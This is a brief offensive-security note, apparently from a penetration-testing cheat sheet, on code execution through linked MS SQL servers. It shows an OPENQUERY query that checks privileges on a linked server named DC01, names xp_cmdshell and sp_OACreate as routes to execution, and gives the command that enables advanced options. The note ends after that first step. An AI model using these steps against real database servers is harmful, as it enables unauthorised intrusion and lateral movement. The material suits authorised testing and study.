# Code Execution

## Perform Query

We use _OPENQUERY_ to perform SQL query on a linked SQL server

```sql
select version from openquery("dc01", 'select SYSTEM_USER')
```

If we see our SYSTEM\_USER on a linked SQL server is _sa_, then we can do code execution on the linked SQL server

Either xp\_cmdshell or sp\_OACreate/sp\_OAMethod. First thing to enable advanced options

```sql
EXEC ('sp_configure ''show advanced options'', 1; reconfigure;') AT DC01
```
